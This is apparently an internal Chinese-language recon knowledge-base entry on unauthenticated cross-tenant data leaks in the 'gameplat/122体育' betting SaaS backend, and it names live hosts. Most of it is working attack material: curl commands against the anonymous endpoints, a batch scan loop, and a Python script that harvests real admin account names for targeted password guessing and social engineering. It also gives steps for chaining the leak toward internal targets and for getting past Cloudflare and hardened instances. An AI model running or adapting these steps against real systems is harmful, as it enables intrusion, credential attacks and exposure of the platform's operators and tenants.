# gameplat/122体育 license=kgtest3 世代测试后端：匿名白名单端点矩阵

## 0. 定位（先看这段，避免重复造条）

这**不是**一个新的漏洞类别，而是既有 gameplat/CN7 系 N-day 在**新世代（kg 前缀）测试构建**上的实例化与端点面扩展：

- 同产品同机制（全局会话过滤器 + 白名单命名空间 + 多租户配置表）已在 kb#287 / kb#913 / kb#559 / kb#566 记录；
- 本条新增的可复用信息只有三样：
  1. **世代指纹变更**：`version/profile/license` 从 `kc<数字>-RELEASE` 变成 `kg<name>-RELEASE`（本例 `kgtest3`），license 是字符串标识而非纯数字租户号；
  2. **测试构建与生产同基础设施**：`kgtest3.abcty8.com` 与 license=186 生产后端 `kc186api.abcty8.com` 同域，匿名响应里直接带出生产租户 `kc186` 的配置行；
  3. **端点面扩展**：在 getPersonalCenter / helpCenter/list / config/system 之外，本世代 `/api/notice/page`、`/api/config/profile`、`/api/customer/customerInfo` 同样免认证可读。

定性：**读侧未授权 + 跨租户信息泄露（medium）**。本条未做任何口令尝试、未触碰写面。

## 1. 前置条件

- 目标是 gameplat / 122体育 / CN7 系多租户 SaaS 后端，接口前缀固定 `/api/`，Spring Boot，Cloudflare/nginx 前置。
- 无需账号、Cookie、Authorization、token、签名头、设备态。
- 本机有系统 HTTP 代理时必须 `curl --noproxy '*'`（requests 用 `trust_env=False`），否则代理页 200 会造成假命中。
- 只发只读 GET，限速 ≥3s/请求。

## 2. 指纹定界

```bash
H='<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}]\n' "https://$H/api/version"
```

```
HTTP/1.1 200
version: kgtest3-RELEASE
builder: 2026-11-05 10:58:31
profile: kgtest3
license: kgtest3
```

判据：四行齐全即认世代。`kg...` 前缀说明这是**新世代/测试构建命名**（与 `kc<license>` 数字世代并列存在），同一运营域下可能同时挂着生产 license 后端。`license` 值可直接作为后续「同 license 找镜像」的关键词，但不要再套数字租户号假设。

## 3. 端点矩阵（实测，同一次匿名会话逐条 GET）

| 端点 | 状态码 / 体积 | 内容 | 判据 |
|---|---|---|---|
| `/api/version` | 200 / 小体积 | version / builder / profile / license | 世代定界 |
| `/api/tenant/setting/getPersonalCenter` | 200 / 2743B | `{"code":0,"message":"操作成功","data":[...]}`，data 内同时含 `tenant="kguat"` 与 `tenant="kc186"` 的 personal_center 行，含 `updateBy` | **`data[].tenant` 去重 ≥2 → 跨租户读成立** |
| `/api/helpCenter/list` | 200 / 74853B | 帮助中心全量，`createBy` 暴露真实运营账号名（admin333 / oldman / martin996 / rocky00 / laopai / three 等） | 账号字典 |
| `/api/activity/list` | 200 / ~37KB | 活动配置，含运营台/支付通道线索（可继续溢出 host） | 内容泄露 |
| `/api/notice/page` | 200 | 公告分页 | 内容泄露 |
| `/api/config/system` | 200 | 系统配置 | 内容泄露 |
| `/api/config/profile` | 200 | 站点档案配置 | 内容泄露 |
| `/api/customer/customerInfo` | 200 | 客服/客户配置 | 内容泄露（本世代新见） |

单发核心验证：

```bash
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}]\n' \
  "https://$H/api/tenant/setting/getPersonalCenter"
```

```json
{"code":0,"message":"操作成功","succeed":true,
 "data":[
   {"id":7245,"tenant":"kguat","settingType":"personal_center","settingCode":"level_1",...,"updateBy":"taylor"},
   ...
   {"id":...,"tenant":"kc186",...}
 ]}
```

注意：`?tenant=xxx` 查询参数被服务端忽略，无法按租户 scope，只能整表拿。

批量扫 + 记体积（免盲试）：

```bash
for p in helpCenter/list activity/list notice/page config/system config/profile customer/customerInfo; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null \
       -w "%{http_code} %{size_download}  $p\n" "https://$H/api/$p"
done
```

## 4. 账号字典提取

```bash
curl -sk --noproxy '*' "https://$H/api/helpCenter/list"  -o hc.json
curl -sk --noproxy '*' "https://$H/api/tenant/setting/getPersonalCenter" -o pc.json
python3 - <<'EOF'
import json
acc = set()
for f, keys in (("hc.json", ("createBy","updateBy")), ("pc.json", ("updateBy",))):
    d = json.load(open(f)).get("data") or []
    for row in d if isinstance(d, list) else []:
        for k in keys:
            v = row.get(k)
            if v: acc.add(v)
print("\n".join(sorted(acc)))
EOF
```

产出的是**真实运营/管理员账号名**，用于对运营管理台做定向小字典或社工素材。不要用大字库打，也不要据此直接判定口令可破——口令面需另行验证。

## 5. 阴性对照（决定定级，必做）

```bash
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}]\n' "https://$H/api/admin/common/config"
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}]\n' "https://$H/api/admin/common/vCode"
```

两者均回：

```
HTTP 200  86B
{"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}
```

**判据必须看 body 长度与 `code`，不能只看 HTTP 状态码**（200 + 86B 就是 401）。对照成立 → 上述泄露来自过滤器白名单命名空间，不是整站无鉴权，定级 medium；不成立（admin 面也 200 出数据）则升级为运营台失守，另行定级。

## 6. 影响与后续用途

- 同一运营域下测试构建与生产后端共存时，**测试后端的匿名读会直接带出生产租户（本例 kc186）的配置行与运营身份**，等于绕过了「测试环境只放测试数据」的假设。
- 运营账号名是后续口令核验/社工的起点；`/api/activity/list` 还能继续溢出运营管理台 host（手法见 kb#924），据此判定后台是否启用验证码/2FA/IP 白名单。
- 与 kb#287 的常量密钥离线解密（`/api/tenant/domain/list`，AES-128-CBC / ZeroPadding）组合，可把本机 api_domain 与内网 chat 地址一并取出，形成「配置泄露 → 内网目标」链。

## 7. 与既有条目的关系

| 条目 | 关系 |
|---|---|
| kb#287 | 同产品 getPersonalCenter 跨租户读的规范写法 + domain/list 常量密钥解密（license=186 世代） |
| kb#913 | license=186 世代 /api/config/* 与 /api/tenant/setting/* 免认证白名单全表 |
| kb#559 | 同产品 helpCenter/list 运营账号字典 + domain/byType 明文导出 |
| kb#566 | 同产品 activity/list 溢运营台 + domain/list AES 解密 |
| kb#867 | 反面：license=258 全实例 getPersonalCenter 恒回空数组（阴性矩阵） |
| **本条** | **kg 新世代/测试构建的指纹 + 匿名白名单端点矩阵 + 「同响应含生产租户」判据；是上列条目的世代扩展，不是新漏洞** |

## 8. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但首字节 `<` | 打到 Cloudflare 挑战页 / SPA 外壳 / 代理页 | 直连源站 IP、加 `--noproxy '*'`、必要时带真实 UA |
| 401 / 403 | 该实例单独加固，或路径不在白名单 | 换同 license/同世代另一台镜像，或换命名空间 |
| 404 Spring JSON | handler 不存在 | 不是漏洞，别硬报 |
| 200 + 86B `{"code":401}` | 有 handler 但要会话 | 写面/后台面到此为止，report 标否证 |
| getPersonalCenter 返回 60B 空数组 | 该 license 世代无数据行（license=258 全矩阵为空） | 换 license / 换世代再测 |
| 体积/账号名与历史不符 | 不同 builder 数据不同 | 一律以本次响应为准，不要套历史回显 |